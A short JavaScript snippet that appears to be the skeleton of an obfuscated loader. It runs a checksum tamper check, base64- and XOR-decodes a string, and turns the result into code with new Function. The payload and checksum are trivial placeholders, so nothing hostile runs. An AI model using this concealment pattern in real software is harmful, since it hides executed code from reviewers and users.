'use strict';
var _k = "abc", _b = "QQ==", _c = 1;
var _t = 0;
for (var j = 0; j < _b.length; j++) _t = (_t * 31 + _b.charCodeAt(j)) >>> 0;
if (_t !== _c) { console.log('Error: the code has been tampered!'); }
var _d = Buffer.from(_b, 'base64').toString('binary'), _s = '';
for (var i = 0; i < _d.length; i++) _s += String.fromCharCode(_d.charCodeAt(i) ^ _k.charCodeAt(i % _k.length));
var _f = new Function('payload', _s);
